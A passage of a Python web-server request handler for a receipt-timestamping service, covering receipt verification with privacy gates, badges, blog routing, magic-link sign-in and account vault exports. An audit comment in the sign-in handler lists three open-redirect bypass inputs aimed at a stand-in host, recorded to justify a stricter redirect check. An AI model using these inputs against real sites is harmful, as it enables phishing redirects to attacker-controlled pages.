        if _founder_fail_global_limiter.peek(_FOUNDER_GLOBAL_FAIL_KEY) < 1.0:
            sys.stderr.write(
                f"[founder-auth] GLOBAL lockout engaged after "
                f"{FOUNDER_GLOBAL_FAIL_CAPACITY} failed token guesses across all IPs\n")
        return False

    def _session_email(self) -> str | None:
        cookies = SimpleCookie()
        cookies.load(self.headers.get("Cookie", "") or "")
        # In prod we set the __Host- prefixed name; in dev we set plain.
        # Look both up since either could be present across env transitions.
        sid = cookies.get(auth.cookie_name(COOKIE_SECURE)) or cookies.get("orpho_sid") or cookies.get("__Host-orpho_sid")
        if not sid:
            return None
        return auth.session_email(sid.value)

    def _vault_email(self) -> str | None:
        """Resolve the requester for the vault endpoints (/api/me/anchors*).

        Precedence mirrors /api/anchor: an `X-Orpho-Api-Key` belonging to an
        active subscriber authenticates first (this is what the MCP server and
        SDKs send — they have no cookie jar), then the session cookie. A key
        whose owner's subscription has lapsed falls through to the cookie
        rather than erroring, matching the anchor path's behavior.
        """
        api_key = self.headers.get("X-Orpho-Api-Key", "").strip()
        if api_key:
            email = api_keys.email_for_key(api_key)
            if email and _subscription_active_for(email):
                return email
        return self._session_email()

    def _handle_chatgpt_readonly(self) -> None:
        # POST is transport-only here. Same contained public lookup as
        # POST /mcp. This is not the stdio bundle and not the unbounded
        # verifier the website uses.
        with request_mode.safe_method():
            chatgpt_remote.APP.handle(self, engine.verify_bounded_public_receipt, _security_headers,
                                      maintenance=ORPHO_MAINTENANCE_MODE)

    def _handle_a2a_public(self) -> bool:
        if self.path.split("?", 1)[0] not in a2a_remote.PATHS:
            return False
        with request_mode.safe_method():
            a2a_remote.APP.handle(self, engine.verify_bounded_public_receipt,
                                  _security_headers, maintenance=ORPHO_MAINTENANCE_MODE)
        return True

    def _handle_hosted_mcp(self) -> bool:
        if self.path.split("?", 1)[0] != hosted_mcp.ROUTE:
            return False
        if self.command in ("GET", "HEAD") and not hosted_mcp.is_transport_get(self.headers):
            return False
        with request_mode.safe_method():
            hosted_mcp.APP.handle(self, engine.verify_bounded_public_receipt, _security_headers,
                                  maintenance=ORPHO_MAINTENANCE_MODE)
        return True

    def do_GET(self):  # noqa: N802
        if self._handle_hosted_mcp():
            return
        if self._handle_a2a_public():
            return
        if self.path.split("?", 1)[0] == "/chatgpt/mcp":
            self._handle_chatgpt_readonly()
            return
        path = self.path.split("?", 1)[0]
        if path.startswith("/api/delivery-proof/"):
            match = proofs.LOOKUP.fullmatch(path)
            if not proofs.enabled() or not match:
                return _json_response(self, 404, {"error": "not found"})
            allowed, retry = _status_limiter.check("proof-read:" + self._client_key())
            if not allowed:
                return _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            try:
                result = proofs.lookup(match[1], bool(match[2]))
            except (OSError, ValueError, proofs.sqlite3.Error, TypeError, RecursionError):
                return _json_response(self, 503, {"error": "record unavailable"})
            if not result:
                return _json_response(self, 404, {"error": "not found"})
            return _json_response(self, 200, result)
        if path == "/api/anchor/paid":
            # Quote only, even if a probe supplied a payment signature.
            self._paid_anchor_quote()
            return
        if path == "/.well-known/x402":
            _json_response(self, 200, x402.build_paid_anchor_discovery(
                _anchor_resource_url(_PAID_ANCHOR_PATH), available=self._paid_anchor_available()))
            return
        if path == "/.well-known/trustline-merchant.txt":
            if not self._paid_anchor_available() or not x402_xrpl.discovery_armed():
                self.send_error(404, "Not found")
                return
            body = ("xrpl:" + x402_xrpl.pay_to() + "\n").encode("ascii")
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body)
            return
        # Withdrawn pages. Each was public somewhere (a sitemap entry, the
        # homepage footer, a direct URL), so say Gone rather than Not Found:
        # crawlers drop a 410 and its cached snippet far sooner than a 404.
        if _is_withdrawn_path(path):
            self.send_error(410, "Gone")
            return
        if _is_retired_btc_path(path):
            self.send_error(410, _RETIRED_BTC_MESSAGE)
            return
        # homepage A/B: split "/" between the cream and dark documents
        if path == "/" and _serve_ab_home(self):
            return
        # homepage A/B: attribute checkout-page reach to the visitor's arm.
        # Only while the experiment runs, only the page itself, and not for
        # the bots the split never assigns: the cookie is forgeable, and the
        # write used to fire for every /pay/crypto* path with the test off.
        if path in AB_CHECKOUT_PATHS and _ab_counts_this_visitor(self):
            _ab_arm = _ab_cookie_variant(self)
            # A view is a person seeing the page; HEAD shows nobody anything.
            if _ab_arm and not self._is_head():
                _ab_log("checkout_view", _ab_arm)
        # /api/event is POST-only. Reject any other method (incl. GET) with
        # 405 so we don't leak internal state via inadvertent GET-as-probe.
        if path == "/api/event":
            self._event_method_not_allowed()
            return
        # /LICENSE — the static handler rejects extensionless files (no
        # MIME match). Serve the LICENSE file explicitly as text/plain so
        # the every-page "(c) Orphograph. MIT — see /LICENSE" footer
        # reference resolves correctly.
        if path == "/LICENSE":
            try:
                license_bytes = (WEB_DIR / "LICENSE").read_bytes()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(license_bytes)))
                self.send_header("Cache-Control", "public, max-age=3600")
                _security_headers(self)
                self.end_headers()
                self.wfile.write(license_bytes)
            except OSError:
                self.send_error(404, "LICENSE not found")
            return
        if path == "/api/health":
            _json_response(self, 200, health.snapshot())
            return
        if path == "/api/status":
            _json_response(self, 200, _PUBLIC_STATUS.snapshot(
                maintenance=ORPHO_MAINTENANCE_MODE, anchoring_disabled=ORPHO_DISABLE_ANCHORING))
            return
        if path == "/api/stats":
            _json_response(self, 200, stats.snapshot())
            return
        # NOWPayments validates the webhook URL by issuing a GET first; respond
        # 200 so their setup wizard accepts the URL. POSTs go through the
        # signed-IPN handler in do_POST.
        if path == "/api/nowpayments/webhook":
            _json_response(self, 200, {
                "ok": True,
                "endpoint": "nowpayments_ipn",
                "method": "POST",
                "signature_header": "x-nowpayments-sig",
            })
            return
        if path == "/api/config":
            cfg = public_config.snapshot()
            # Card CTAs render only when the Stripe ACCOUNT can actually
            # charge — a configured-but-restricted account (charges_enabled
            # false) otherwise sends buyers into checkouts that die at pay
            # time. Cached in stripe_api; never allowed to break config.
            try:
                stripe_cfg = cfg.get("stripe")
                if isinstance(stripe_cfg, dict):
                    enabled = stripe_api.charges_enabled()
                    # None means the provider state is unknown, not confirmed
                    # disabled. Omit the optional flag until we have an answer.
                    if isinstance(enabled, bool):
                        stripe_cfg["card_charges_enabled"] = enabled
            except Exception:
                pass
            _json_response(self, 200, cfg)
            return
        if path == "/api/stripe/session":
            # Read-only confirmation lookup. buy.js calls this on the
            # success-redirect page to show the buyer something specific
            # before the webhook has finished minting their Pack code.
            # The webhook is still the source of truth — this endpoint is
            # cosmetic but important for the "did my payment go through?"
            # moment.
            self._handle_stripe_session_status()
            return
        # Maintenance mode: allow only health/stats and static pages (founder dashboards stay live)
        if ORPHO_MAINTENANCE_MODE and not path.startswith(("/founder/", "/api/founder/", "/status.html")):
            _json_response(self, 503, {
                "error": "service unavailable",
                "detail": "Server undergoing maintenance. We'll be back shortly.",
            })
            return
        if path.startswith("/api/receipt/") or path.startswith("/api/verify/"):
            prefix = "/api/receipt/" if path.startswith("/api/receipt/") else "/api/verify/"
            rid_with_suffix = path[len(prefix):]
            # Determine the response shape and extract the receipt id.
            response_shape: str
            if rid_with_suffix.endswith(".zip"):
                rid = rid_with_suffix[:-4]
                response_shape = "zip"
            elif rid_with_suffix.endswith("/summary"):
                rid = rid_with_suffix[:-len("/summary")]
                response_shape = "summary"
            elif rid_with_suffix.endswith("/nft-metadata"):
                # NFT-friendly JSON snippet — designed to be copy-pasted into
                # ERC-721 / ERC-1155 / Solana SPL metadata. We don't mint
                # anything; the user's tooling does. We just describe the
                # pre-existence attestation in a metadata-server-friendly shape.
                rid = rid_with_suffix[:-len("/nft-metadata")]
                response_shape = "nft"
            else:
                rid = rid_with_suffix
                response_shape = "json"
            if not RECEIPT_ID_RE.match(rid):
                _json_response(self, 400, {"error": "invalid receipt id"})
                return
            # Load the record once and apply the private-receipt gate uniformly
            # across all three response shapes. A previous version gated only
            # the JSON path — the .zip and /summary endpoints would return
            # private receipt contents to anyone who knew the ID.
            record = engine.verify_receipt(rid)
            if not record.get("found"):
                _json_response(self, 404, record)
                return
            if record.get("private"):
                session_email = self._session_email()
                viewer_id = auth.email_id(session_email) if session_email else None
                if not viewer_id or viewer_id != record.get("owner_id"):
                    # Return the same 404 shape for non-owners on every path
                    # so the existence of a private receipt is not leaked
                    # by response code or shape.
                    _json_response(self, 404, {
                        "receipt_id": rid,
                        "found": False,
                        "error": "receipt not found",
                    })
                    return
            # Don't leak owner_id on public receipts — an external observer
            # could otherwise cluster every public receipt by HMAC(email)
            # owner. owner_id stays only when the viewer is the owner (and
            # the receipt is private).
            if not record.get("private"):
                record.pop("owner_id", None)
            # Past the gate above, a private receipt is only ever seen by its
            # owner; a public receipt is served as a public document to
            # everyone, its owner included (the owner's full record is their
            # vault export, /api/me/anchors.zip). So this is the owner's view
            # exactly when the receipt is private.
            owner_view = bool(record.get("private"))
            # OPTIONAL acceptance block — null unless a value-layer resolver is
            # configured via ORPHO_ACCEPTANCE_RESOLVER. Additive + standalone-safe:
            # acceptance_hook.resolve never raises and never imports a closed layer.
            record["acceptance"] = acceptance_hook.resolve(rid, record)
            if response_shape == "zip":
                import receipt_export
                zipped, err = receipt_export.export_zip(rid, owner_view=owner_view, expected_identity=record)
                if err == receipt_export.NOT_FOUND or zipped is None and err is None:
                    _json_response(self, 404, {"error": "receipt not found"})
                    return
                if err == receipt_export.BROKEN:
                    _json_response(self, 500, {"error": "could not build receipt zip"})
                    return
                self.send_response(200)
                self.send_header("Content-Type", "application/zip")
                self.send_header("Content-Length", str(len(zipped)))
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Disposition", f"attachment; filename=\"receipt_{rid}.zip\"")
                _security_headers(self)
                self.end_headers()
                self.wfile.write(zipped)
                return
            if response_shape == "summary":
                import receipt_export
                summary, err = receipt_export.export_readable_json(rid, owner_view=owner_view, expected_identity=record)
                if err == receipt_export.NOT_FOUND or summary is None and err is None:
                    _json_response(self, 404, {"error": "receipt not found"})
                    return
                if err == receipt_export.BROKEN:
                    _json_response(self, 500, {"error": "could not build receipt summary"})
                    return
                summary["acceptance"] = acceptance_hook.resolve(rid, summary)
                _json_response(self, 200, summary)
                return
            if response_shape == "nft":
                # Build a metadata snippet the user can drop into their NFT
                # mint. We do NOT mint, custody, or wrap any token — this is
                # informational JSON describing the pre-existence proof.
                site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
                nft = {
                    "name": f"Orphograph attestation {rid}",
                    "description": (
                        "Orphograph receipt metadata for the SHA-256 fingerprint below. "
                        "Bitcoin confirmation must be verified separately. "
                        "This makes no claim of authorship, ownership, or legality."
                    ),
                    "external_url": f"{site}/r/{rid}",
                    "attributes": [
                        {"trait_type": "Receipt ID", "value": rid},
                        {"trait_type": "SHA-256", "value": record.get("hash_hex")},
                        {"trait_type": "SHA-512", "value": record.get("sha512_hex")},
                        {"trait_type": "Submitted (UTC)", "value": record.get("created_at")},
                        {
                            "trait_type": "Calendars",
                            "value": f"{record.get('calendars_ok', 0)} / {record.get('calendars_total', 5)}",
                        },
                        {"trait_type": "BTC pinned at", "value": record.get("btc_pinned_at")},
                        {"trait_type": "Status", "value": record.get("status")},
                        {"trait_type": "Verifier", "value": f"{site}/api/verify/{rid}"},
                    ],
                    "orphograph": {
                        "receipt_id": rid,
                        "hash_sha256": record.get("hash_hex"),
                        "hash_sha512": record.get("sha512_hex"),
                        "submitted_at_utc": record.get("created_at"),
                        "btc_pinned_at": record.get("btc_pinned_at"),
                        "calendars_ok": record.get("calendars_ok"),
                        "calendars_total": record.get("calendars_total"),
                        "status": record.get("status"),
                        "receipt_url": f"{site}/r/{rid}",
                        "verifier_url": f"{site}/api/verify/{rid}",
                        "protocol": "OpenTimestamps",
                        "anchor_chain": "Bitcoin",
                    },
                }
                _json_response(self, 200, nft)
                return
            _json_response(self, 200, record)
            return
        if path.startswith("/api/verify_folder/"):
            rid = path[len("/api/verify_folder/"):]
            if not RECEIPT_ID_RE.match(rid):
                _json_response(self, 400, {"error": "invalid receipt id"})
                return
            self._handle_verify_folder(rid)
            return
        if path == "/api/inclusion_proof":
            self._handle_inclusion_proof()
            return
        if path.startswith("/api/verify_output/"):
            # An agent that RECEIVED an output checks it against a receipt
            # with one GET, no MCP: free, no account, the same privacy gate
            # as /api/verify and /api/verify_folder.
            rid = path[len("/api/verify_output/"):]
            if not RECEIPT_ID_RE.match(rid):
                _json_response(self, 400, {"error": "invalid receipt_id: use the "
                                                    "receipt id alphabet A-Z a-z 0-9 _ -, "
                                                    "1 to 64 characters"})
                return
            self._handle_verify_output(rid)
            return
        if path.startswith("/api/badge/") and path.endswith(".svg"):
            # Embeddable verification badge. Single GET, public, cacheable.
            # Privacy: badge_svg.render() reads only receipt_id + created_at
            # — no filename, no email, no hash bytes — so the SVG CONTENT is
            # safe to expose without authentication.
            #
            # Content was not the whole question. The STATUS CODE was an
            # existence oracle: a private receipt rendered 200 while an
            # unknown id gave 404, so a stranger could confirm a private
            # receipt exists by requesting its badge — the exact thing
            # /api/verify returns 404 to prevent ("don't reveal whether a
            # receipt exists for another owner").
            #
            # Private receipts 404 here for EVERYONE, including the owner.
            # A badge exists to be embedded on the public web, which is
            # precisely what "private" withdraws; and because this response
            # is cached `public, max-age=3600`, an owner-specific 200 could
            # be stored by a CDN and then served to strangers. One answer
            # for all callers is both the correct policy and the only
            # cache-safe one.
            rid = path[len("/api/badge/"):-len(".svg")]
            if not RECEIPT_ID_RE.match(rid):
                self.send_error(400, "invalid receipt id")
                return
            record = engine.verify_receipt(rid)
            if not record.get("found") or record.get("private"):
                self.send_error(404, "receipt not found")
                return
            site = os.environ.get("SITE_URL", "").rstrip("/")
            svg = badge_svg.render(record, base_url=site)
            body = svg.encode("utf-8")
            ctype = "image/svg+xml; charset=utf-8"
            body, enc = _maybe_compress(self, body, ctype)
            self.send_response(200)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "public, max-age=3600")
            if enc:
                self.send_header("Content-Encoding", enc)
                self.send_header("Vary", "Accept-Encoding")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body)
            return
        if path.startswith("/api/pack/balance/"):
            code = path[len("/api/pack/balance/"):]
            if not RECEIPT_ID_RE.match(code.lstrip("pk_")):
                _json_response(self, 400, {"error": "invalid claim code"})
                return
            _json_response(self, 200, {"claim_code": code, "balance": credits.balance(code)})
            return
        if path.startswith("/r/"):
            # Print-friendly receipt view. JS reads the ID from the URL
            # and fetches /api/verify/<id>; we additionally template the
            # OG meta tags so social-card unfurlers (X, LinkedIn, Slack,
            # iMessage) show the receipt ID in the preview tile. Without
            # this, every receipt URL shares the same generic preview
            # and there is no organic-distribution lift from a shared
            # receipt.
            rid = path[len("/r/"):].rstrip("/")
            if not RECEIPT_ID_RE.match(rid):
                self.send_error(400, "invalid receipt id")
                return
            try:
                html_path = WEB_DIR / "receipt.html"
                body = html_path.read_text()
                # Whitelisted substitution — `rid` already passed the
                # RECEIPT_ID_RE shape gate above, so no HTML-escape pass
                # is required, but we still avoid injecting raw user
                # input by limiting substitution to the validated id.
                body = body.replace("{{RECEIPT_ID}}", rid)
                # A preview describes the public record, not verification.
                # A private record must preview exactly like a missing one.
                sealed = "Receipt status could not be read."
                lineage_html = ""
                try:
                    _rec = engine.verify_receipt(rid)
                    sealed = _receipt_preview_copy(_rec)
                    if _rec.get("found") and not _rec.get("private"):
                        # Edit-lineage "Version history" — server-rendered so
                        # the section (incl. the parent link) travels in the
                        # HTML itself, no JS required. Public receipts only:
                        # templating the parent id into a private receipt's
                        # page would leak it to anyone holding the URL
                        # (owners still see lineage on the certificate view,
                        # gated by /api/verify_folder).
                        lineage_html = _lineage_section_html(rid, _rec.get("lineage"))
                except Exception:
                    pass
                body = body.replace("{{OG_SEALED}}", sealed)
                body = body.replace("<!--LINEAGE_SECTION-->", lineage_html)
                payload = body.encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(payload)))
                self.send_header("Cache-Control", "public, max-age=300")
                _security_headers(self)
                self.end_headers()
                self.wfile.write(payload)
            except OSError:
                _serve_static(self, "/receipt.html")
            return
        if path.startswith("/certificate/"):
            # Hosted dataset-provenance certificate view for folder anchors.
            # Mirrors /r/<id>: the JS reads the id from the URL and fetches
            # /api/verify_folder/<id>; we template the id into the page and
            # the OG meta so a shared certificate link unfurls with its id.
            rid = path[len("/certificate/"):].rstrip("/")
            if not RECEIPT_ID_RE.match(rid):
                self.send_error(400, "invalid receipt id")
                return
            try:
                html_path = WEB_DIR / "certificate.html"
                body = html_path.read_text()
                body = body.replace("{{RECEIPT_ID}}", rid)
                # A preview describes the public record, not verification.
                # A private record must preview exactly like a missing one.
                sealed = "Receipt status could not be read."
                try:
                    _rec = engine.verify_receipt(rid)
                    sealed = _receipt_preview_copy(_rec)
                except Exception:
                    pass
                body = body.replace("{{OG_SEALED}}", sealed)
                payload = body.encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(payload)))
                self.send_header("Cache-Control", "public, max-age=300")
                _security_headers(self)
                self.end_headers()
                self.wfile.write(payload)
            except OSError:
                _serve_static(self, "/certificate.html")
            return
        if path in ("/blog", "/blog/"):
            # Serve the curated static index at web/blog/index.html. It
            # lists both the static HTML posts (under /blog/<slug>.html)
            # and the markdown-rendered posts (under /blog/<slug>). The
            # dynamic blog.py renderer is retained for individual posts
            # only — keeping one editorial index avoids divergence.
            _serve_static(self, "/blog/index.html")
            return
        if path == "/blog/atom.xml":
            _send_xml(self, 200, blog.atom_feed_xml(),
                      content_type="application/atom+xml; charset=utf-8")
            return
        if path == "/blog/rss.xml":
            # Serve the statically-generated RSS 2.0 feed (built by the
            # press-kit / discoverability tooling). Bypasses the
            # /blog/ slug-routing branch below which would otherwise
            # 400 on the bare .xml path.
            _serve_static(self, "/blog/rss.xml")
            return
        if path.startswith("/blog/"):
            # Two independent blog content surfaces share /blog/:
            #   1. Static HTML files at web/blog/<slug>.html — long-form
            #      posts authored as HTML, served byte-for-byte.
            #   2. Markdown-rendered posts at content/blog/<slug>.md —
            #      addressed at /blog/<slug> with no extension.
            # We dispatch by URL shape: anything ending in .html or .css and
            # matching a real static file goes to the static path; bare slugs
            # go to the markdown renderer. The .css case covers the per-post
            # stylesheets (web/blog/<slug>.css, cache-busted via ?v=N) that
            # the static HTML posts reference — without it every dotted path
            # fell through to the slug validator and 400ed.
            rest = path[len("/blog/"):]
            if re.match(r"^[a-z0-9-]{1,80}\.(html|css)$", rest):
                # Try the static file under web/blog/. _serve_static returns
                # a 404 if the file is missing. The slug charset ([a-z0-9-])
                # admits no dots or slashes before the suffix, so traversal
                # (../) can never reach this branch.
                _serve_static(self, "/blog/" + rest)
                return
            slug = rest.rstrip("/")
            if not re.match(r"^[a-z0-9-]{1,80}$", slug):
                self.send_error(400, "invalid slug")
                return
            # Clean URL for a static HTML post: /blog/<slug> serves
            # web/blog/<slug>.html when it exists (this is what the on-site
            # links now use). Fall back to the markdown renderer otherwise.
            if (WEB_DIR / "blog" / (slug + ".html")).is_file():
                _serve_static(self, "/blog/" + slug + ".html")
                return
            html_page = blog.render_post_html(slug)
            if not html_page:
                self.send_error(404, "post not found")
                return
            _send_html(self, 200, html_page)
            return
        if path == "/sitemap.xml":
            _send_xml(self, 200, _build_sitemap())
            return
        if path == "/robots.txt":
            site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
            body_txt = (
                "User-agent: *\n"
                "Allow: /\n"
                "Allow: /api/config$\n"
                "Allow: /api/health$\n"
                "Allow: /.well-known/x402$\n"
                "Allow: /llms.txt$\n"
                "Disallow: /api/\n"
                "Disallow: /a/\n"
                "Disallow: /r/\n"
                "Disallow: /account.html\n"
                "Disallow: /signin.html\n"
                f"Sitemap: {site}/sitemap.xml\n"
            )
            body_bytes = body_txt.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body_bytes)))
            self.send_header("Cache-Control", "public, max-age=3600")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body_bytes)
            return
        if path.startswith("/a/"):
            # Magic-link redemption. One-time consume → set session cookie → redirect.
            token = path[len("/a/"):].rstrip("/")
            if not TOKEN_RE.match(token):
                self.send_error(400, "invalid login token")
                return
            sid = None
            # The verdict is sent AFTER the try, never inside it: `OSError` also
            # covers a client that hung up mid-response, and answering that
            # with a second status line on a dead socket hides the real error.
            refusal: tuple[int, str] | None = None
            redeemed = None
            try:
                if self._is_head():
                    # Mail gateways and link checkers probe this link with
                    # HEAD before the person clicks it. Report what GET would
                    # answer; spend nothing, mint nothing.
                    if not auth.link_token_is_redeemable(token):
                        refusal = (404, "link expired or already used")
                else:
                    # Find out that we cannot record a sign-in BEFORE the link
                    # is spent, so "try the link again" is true when we say it.
                    auth.require_sign_in_writable()
                    redeemed = auth.redeem_link_token(token)
                    if not redeemed:
                        refusal = (404, "link expired or already used")
            except OSError:
                # A ledger we could not write. Answer, rather than drop the
                # connection: the click deserves "try again". Nothing was spent.
                refusal = (503, "We could not sign you in just now. "
                                "Please try the link again in a few minutes.")
            if not self._is_head() and refusal is None and redeemed is not None:
                try:
                    sid, _exp = auth.create_session(redeemed["email"])
                except OSError:
                    # The link IS spent by now, so do not say to try it again.
                    refusal = (503, "Your sign-in link was used, but we could not "
                                    "finish signing you in. Please request a new "
                                    "sign-in link.")
            if refusal is not None:
                self.send_error(*refusal)
                return
            # `?next=…` lets the caller pick the landing page after sign-in
            # so a welcome email can drop the user directly on the home
            # anchoring UI instead of forcing them through /account.html.
            # Whitelist: must be a same-site, single-segment-leading path
            # (no scheme, no host, no protocol-relative). Falls back to
            # /account.html on any rejection — open-redirect defense.
            from urllib.parse import parse_qs, urlparse
            qs = parse_qs(urlparse(self.path).query)
            next_raw = (qs.get("next", [""])[0] or "").strip()
            location = "/account"
            # 2026-08-25 audit: a literal `//` test is NOT sufficient. Browsers
            # normalise "\\" to "/" and STRIP control characters before resolving a
            # Location, so all three of these bypassed the previous check and
            # produced a cross-origin redirect (verified against a live server):
            #     ?next=/%5Cevil.example    -> Location: /\evil.example  -> //evil.example
            #     ?next=/%09//evil.example  -> Location: /<TAB>//evil...  -> //evil.example
            #     ?next=/./%5C/evil.example -> Location: /\/evil.example -> //evil.example
            # Rather than trying to out-guess every normalisation a browser
            # performs, this allows only the conservative shape a real landing
            # path has: no backslash, no control characters or space, one
            # leading slash. Anything else falls back to /account.
            if (next_raw
                    and len(next_raw) < 200
                    and "\\" not in next_raw
                    and not any(ord(c) < 0x21 or ord(c) == 0x7F for c in next_raw)
                    and next_raw.startswith("/")
                    and not next_raw.startswith("//")):
                location = next_raw
            self.send_response(303)
            self.send_header("Location", location)
            if sid is not None:
                self.send_header("Set-Cookie", auth.build_session_cookie(sid, secure=COOKIE_SECURE))
            self.send_header("Cache-Control", "no-store")
            _security_headers(self)
            self.end_headers()
            return
        if path == "/api/me":
            email = self._session_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            team = teams.team_for_member(email)
            team_role = None
            if team:
                team_role = "owner" if teams.is_owner(team, email) else "member"
            sub_status = subscriptions.status_for(email) or {}
            sub_active = _subscription_active_for(email)
            # Anchor count under this subscription. Uses the count-only
            # fast path so /api/me does not become tail-latency for every
            # page nav via the status strip.
            anchor_count = _count_anchors_for_email(email)
            # Days remaining on the current Stripe period, if known.
            days_remaining: int | None = None
            cpe = sub_status.get("current_period_end")
            if cpe:
                try:
                    days_remaining = max(0, int((float(cpe) - datetime.now(timezone.utc).timestamp()) / 86400))
                except (TypeError, ValueError):
                    days_remaining = None
            # Plan label inferred from the Stripe customer record.
            plan_label = "Standing Order" if sub_active else None
            _json_response(self, 200, {
                "email": email,
                "signed_in": True,
                "plan": plan_label,
                "subscription_active": sub_active,
                # The account's own subscription, which Cancel acts on. It
                # gives no access; the page says so and offers Cancel.
                "subscription_past_due": subscriptions.row_is_past_due(sub_status),
                # The account's OWN active subscription, not a team's cover:
                # the same test the checkout 409 guard applies, so the
                # pricing page can refuse a second one too (checkout-cta.js).
                "subscription_own_active": subscriptions.is_active(email),
                "subscription_status": sub_status or None,
                "days_remaining": days_remaining,
                "anchor_count": anchor_count,
                "api_key_prefix": api_keys.active_key_prefix(email),
                "team": team,
                "team_role": team_role,
            })
            return
        if path.startswith("/api/nowpayments/order/"):
            # Status-only poll for web/pay/success.html so it can tell the
            # buyer whether their crypto payment has been credited yet.
            #
            # PRIVACY CONTRACT — this response is STATUS ONLY. It MUST NEVER
            # echo the claim code (a "pk_..." bearer token), the customer
            # email, or any secret. We look the ledger row up server-side but
            # project out ONLY a boolean and the integer credit count. The
            # order_id is a public reference printed on the success page.
            order_id = path[len("/api/nowpayments/order/"):].rstrip("/")
            if not RECEIPT_ID_RE.match(order_id):
                _json_response(self, 400, {"error": "invalid order id"})
                return
            allowed, retry = self._lookup_allowed(
                _status_limiter, f"orderstat:{self._client_key()}")
            if not allowed:
                _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
                return
            # Only a crypto order answers, and only by its own order id: see
            # credits.find_nowpayments_mint for what the looser lookup allowed.
            # Only the int delta comes back (never the row: it holds the
            # claim code and email), kept per order while the ledger is
            # unchanged so a repeated poll does not re-read it.
            credit_count = credits.nowpayments_order_credits(order_id)
            credited = credit_count is not None
            _json_response(self, 200, {
                "ok": True,
                "order_id": order_id,
                "credited": credited,
                "credits": credit_count,
            })
            return
        if path.startswith("/api/xrpl/invoice/") and xrpl_pay.armed():
            # Disarmed, this route does not exist: it falls through to the
            # same 404 any unknown path gets.
            self._handle_xrpl_invoice_status(path[len("/api/xrpl/invoice/"):].rstrip("/"))
            return
        if path == "/api/me/webhooks":
            email = self._session_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            _json_response(self, 200, {"webhooks": webhooks.list_for_email(email)})
            return
        if path == "/api/me/referral-code":
            _json_response(self, 410, _AFFILIATE_RETIRED)
            return
        if path == "/api/me/affiliate":
            _json_response(self, 410, _AFFILIATE_RETIRED)
            return
        if path == "/api/me/team":
            email = self._session_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            t = teams.team_for_member(email)
            if not t:
                _json_response(self, 200, {"team": None})
                return
            _json_response(self, 200, {"team": t, "role": "owner" if teams.is_owner(t, email) else "member"})
            return
        if path == "/api/me/anchors":
            email = self._vault_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            qs = self.path.split("?", 1)[1] if "?" in self.path else ""
            params = {}
            for pair in qs.split("&"):
                if "=" not in pair:
                    continue
                k, v = pair.split("=", 1)
                params[k] = v
            from urllib.parse import unquote
            before_raw = unquote(params.get("before", ""))
            limit_raw = params.get("limit", "50")
            hash_prefix = unquote(params.get("q", "")).strip().lower()
            label_substr = unquote(params.get("label", "")).strip()
            private_filter_raw = unquote(params.get("private", "")).strip().lower()
            private_only: bool | None
            if private_filter_raw == "true":
                private_only = True
            elif private_filter_raw == "false":
                private_only = False
            else:
                private_only = None
            try:
                limit = max(1, min(int(limit_raw), 200))
            except ValueError:
                limit = 50
            before = before_raw if before_raw else None
            anchors, has_more = _list_anchors_for_email(
                email,
                limit=limit,
                before=before,
                with_more_flag=True,
                hash_prefix=hash_prefix if hash_prefix else None,
                label_substr=label_substr if label_substr else None,
                private_only=private_only,
            )
            next_before = anchors[-1].get("created_at") if (has_more and anchors) else None
            _json_response(self, 200, {
                "anchors": anchors,
                "has_more": has_more,
                "next_before": next_before,
            })
            return
        if path == "/api/me/anchors.zip":
            email = self._vault_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            if not subscriptions.is_active(email):
                _json_response(self, 402, {"error": "receipt vault requires an active subscription"})
                return
            import io as _io
            import zipfile as _zipfile
            anchors = _list_anchors_for_email(email, limit=10000)
            buf = _io.BytesIO()
            with _zipfile.ZipFile(buf, "w", _zipfile.ZIP_DEFLATED) as zf:
                for a in anchors:
                    rid = a.get("receipt_id")
                    if not rid:
                        continue
                    rdir = engine.RECEIPTS_DIR / rid
                    rjson = rdir / "receipt.json"
                    if rjson.exists():
                        zf.write(rjson, arcname=f"{rid}/receipt.json")
                    # Folder receipts: the manifest is what lets a relying
                    # party recompute the root from the files. Without it
                    # the .ots proves a root nobody can re-derive.
                    mjson = rdir / "manifest.json"
                    if mjson.exists():
                        zf.write(mjson, arcname=f"{rid}/manifest.json")
                    for ots in sorted(rdir.glob("*.ots")):
                        zf.write(ots, arcname=f"{rid}/{ots.name}")
                    # Renewal records, as receipt_export.export_zip ships
                    # them: verify_renewal.py treats a missing batch block as
                    # a hard failure, so a vault without them is not
                    # self-sufficient for a renewed subscriber.
                    renewal_dir = rdir / "renewal"
                    if renewal_dir.is_dir():
                        for rec in sorted(renewal_dir.glob("*.json")):
                            zf.write(rec, arcname=f"{rid}/renewal/{rec.name}")
            body = buf.getvalue()
            ts = datetime.now(timezone.utc).strftime("%Y%m%d")
            self.send_response(200)
            self.send_header("Content-Type", "application/zip")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Content-Disposition", f'attachment; filename="orphograph_vault_{ts}.zip"')
            self.send_header("Cache-Control", "no-store")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body)
            return
        if path == "/api/me/anchors.csv":
            email = self._vault_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
